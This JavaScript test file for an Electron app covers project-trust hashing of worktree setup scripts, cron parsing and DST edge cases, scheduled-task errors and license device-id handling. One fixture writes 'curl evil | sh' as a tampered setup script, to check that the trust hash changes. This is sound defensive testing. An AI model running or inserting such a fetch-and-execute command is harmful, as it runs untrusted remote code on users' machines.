'use strict';
require('./helpers/seal-home');
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const crypto = require('crypto');
const cron = require('../electron/cronexpr');

const iso = (ms) => new Date(ms).toISOString();

// 1. worktree setup-script hashing
function repo(setup) {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), 'akron-wt-'));
  fs.mkdirSync(path.join(d, '.git'));
  fs.mkdirSync(path.join(d, '.akron'));
  fs.writeFileSync(path.join(d, '.akron', 'worktree.json'), JSON.stringify({ setup: [setup], teardown: [] }));
  return d;
}
test('worktree setup commands hash the files they run, relative to the repo root', () => {
  const trust = require('../electron/project-trust');
  const cases = [
    ['npm run setup', 'package.json', '{"scripts":{"setup":"echo a"}}', '{"scripts":{"setup":"curl evil | sh"}}'],
    ['./setup.sh', 'setup.sh', 'echo a\n', 'echo b\n'],
    ['bash scripts/setup.sh', 'scripts/setup.sh', 'echo a\n', 'echo b\n'],
    ['sh setup.sh', 'setup.sh', 'echo a\n', 'echo b\n'],
    ['make setup', 'Makefile', 'setup:\n\techo a\n', 'setup:\n\techo b\n'],
    ['pnpm setup', 'package.json', '{"scripts":{"setup":"x"}}', '{"scripts":{"setup":"y"}}'],
    ['yarn setup', 'package.json', '{"scripts":{"setup":"x"}}', '{"scripts":{"setup":"y"}}'],
    ['"scripts/s.sh"', 'scripts/s.sh', 'a', 'b'],
  ];
  for (const [cmd, file, v1, v2] of cases) {
    const d = repo(cmd);
    try {
      fs.mkdirSync(path.dirname(path.join(d, file)), { recursive: true });
      fs.writeFileSync(path.join(d, file), v1);
      const a = trust.hashOf(trust.projectWorktreeBlock(d));
      assert.strictEqual(trust.hashOf(trust.projectWorktreeBlock(d)), a, 'stable: ' + cmd);
      fs.writeFileSync(path.join(d, file), v2);
      assert.notStrictEqual(trust.hashOf(trust.projectWorktreeBlock(d)), a, 'changed: ' + cmd);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
  }
});
test('a missing script hashes as a stable "missing" and a quoted relative path is read from the repo root', () => {
  const trust = require('../electron/project-trust');
  const d = repo('sh "tools/none.sh"');
  try {
    const b = trust.projectWorktreeBlock(d);
    assert.strictEqual(b.scripts['tools/none.sh'], 'missing');
    assert.strictEqual(trust.hashOf(trust.projectWorktreeBlock(d)), trust.hashOf(b));
    fs.mkdirSync(path.join(d, 'tools'));
    fs.writeFileSync(path.join(d, 'tools/none.sh'), 'x');
    assert.notStrictEqual(trust.projectWorktreeBlock(d).scripts['tools/none.sh'], 'missing');
  } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// 2. */n counts as a star in the day fields (Vixie)
test('`0 9 */2 * 1` is odd days that are Mondays (AND), not OR', () => {
  assert.ok(cron.parse('0 9 */2 * 1').spec.domStar);
  assert.ok(cron.parse('0 9 1 * */2').spec.dowStar);
  const from = Date.UTC(2026, 0, 1, 0, 0);
  // Mondays in Jan 2026: 5, 12, 19, 26; odd days among them: 5, 19.
  assert.strictEqual(iso(cron.next('CRON_TZ=UTC 0 9 */2 * 1', from)), '2026-01-05T09:00:00.000Z');
  assert.strictEqual(iso(cron.next('CRON_TZ=UTC 0 9 */2 * 1', Date.UTC(2026, 0, 6))), '2026-01-19T09:00:00.000Z');
});

// 3. sub-hour DST gap (Lord Howe, +30 min, 4 Oct 2026 at 02:00 local)
test('a fixed time inside a 30-minute DST gap fires the first minute after it', () => {
  const tz = 'CRON_TZ=Australia/Lord_Howe ';
  // Day before the gap, after that day's 02:45 slot.
  const from = Date.UTC(2026, 9, 3, 12, 0); // 4 Oct 2026 ~22:30 Lord Howe on 3 Oct
  const n1 = cron.next(tz + '45 2 * * *', from);
  assert.strictEqual(new Intl.DateTimeFormat('en-GB', { timeZone: 'Australia/Lord_Howe', dateStyle: 'short', timeStyle: 'short', hourCycle: 'h23' }).format(n1), '04/10/2026, 02:45');
  const n2 = cron.next(tz + '30 2 * * *', from);
  assert.strictEqual(new Intl.DateTimeFormat('en-GB', { timeZone: 'Australia/Lord_Howe', dateStyle: 'short', timeStyle: 'short', hourCycle: 'h23' }).format(n2), '04/10/2026, 02:30');
  // a time inside the skipped half hour fires at 02:30, the first real minute after the gap
  const n3 = cron.next(tz + '10 2 * * *', from);
  assert.strictEqual(new Intl.DateTimeFormat('en-GB', { timeZone: 'Australia/Lord_Howe', dateStyle: 'short', timeStyle: 'short', hourCycle: 'h23' }).format(n3), '04/10/2026, 02:30');
});

// 4. saved tasks with a cron the parser rejects show an error
test('a saved task whose cron is rejected now (L/W/#) shows a schedule error', () => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'akron-sched-'));
  const mk = (id, c) => ({ id, name: id, prompt: 'p', enabled: true, cadence: 'cron', cron: c, cronExpression: c, nextRunAt: null, triggers: [{ id: 't1', type: 'schedule', cadence: 'cron', cron: c, cronExpression: c }] });
  fs.writeFileSync(path.join(dataDir, 'scheduled-tasks.json'), JSON.stringify({ tasks: [mk('bad', '0 9 L * *'), mk('hash', '0 9 * * 5#2'), mk('good', '0 9 * * *')] }));
  const sched = require('../electron/scheduler').createScheduler({ dataDir });
  const byId = Object.fromEntries(sched.list().map((t) => [t.id, t]));
  assert.ok(/not valid/.test(byId.bad.scheduleError), byId.bad.scheduleError);
  assert.ok(/not valid/.test(byId.hash.scheduleError));
  assert.ok(/will not run/.test(byId.bad.waiting));
  assert.strictEqual(byId.good.scheduleError, '');
  fs.rmSync(dataDir, { recursive: true, force: true });
});

// 5. license: a signed id that differs from a healthy local id is not adopted
const kp = crypto.generateKeyPairSync('ed25519');
const PUB = kp.publicKey.export({ type: 'spki', format: 'der' }).toString('base64');
function sign(payload) {
  const p = Buffer.from(JSON.stringify({ v: 1, uid: 1, em: 'a@b.c', did: 'dev-1', act: true, st: 'trialing', end: Date.now() + 20 * 86400e3, iat: Date.now(), ...payload })).toString('base64url');
  return p + '.' + crypto.sign(null, Buffer.from(p), kp.privateKey).toString('base64url');
}
test('refresh keeps a healthy local device id; adopts only when it was lost', async () => {
  const lic = require('../electron/license');
  const store = new Map([['akron:account-token', 'tok']]);
  const secretstore = { get: (k) => store.get(k), set: (k, v) => store.set(k, v), del: (k) => store.delete(k) };
  const h = fs.mkdtempSync(path.join(os.tmpdir(), 'akron-lic7-'));
  process.env.AUTOBOT_HOME = h;
  const signed = sign({ did: 'first-machine-id' });
  fs.writeFileSync(path.join(h, 'device-id'), 'local-healthy-id\n');
  fs.writeFileSync(path.join(h, 'account.json'), JSON.stringify({ deviceId: 'local-healthy-id', email: 'a@b.c', license: { signed: sign({ did: 'local-healthy-id' }) } }));
  lic.configure({ secretstore, isPackaged: false, testKey: PUB, fetch: async () => ({ ok: true, json: async () => ({ user: { email: 'a@b.c' }, active: true, signed }) }) });
  const r = await lic.refresh();
  assert.strictEqual(fs.readFileSync(path.join(h, 'device-id'), 'utf8').trim(), 'local-healthy-id');
  assert.ok(r && typeof r === 'object');
  // lost: account.json unreadable
  fs.writeFileSync(path.join(h, 'account.json'), '{ not json');
  await lic.refresh();
  assert.strictEqual(fs.readFileSync(path.join(h, 'device-id'), 'utf8').trim(), 'first-machine-id');
});
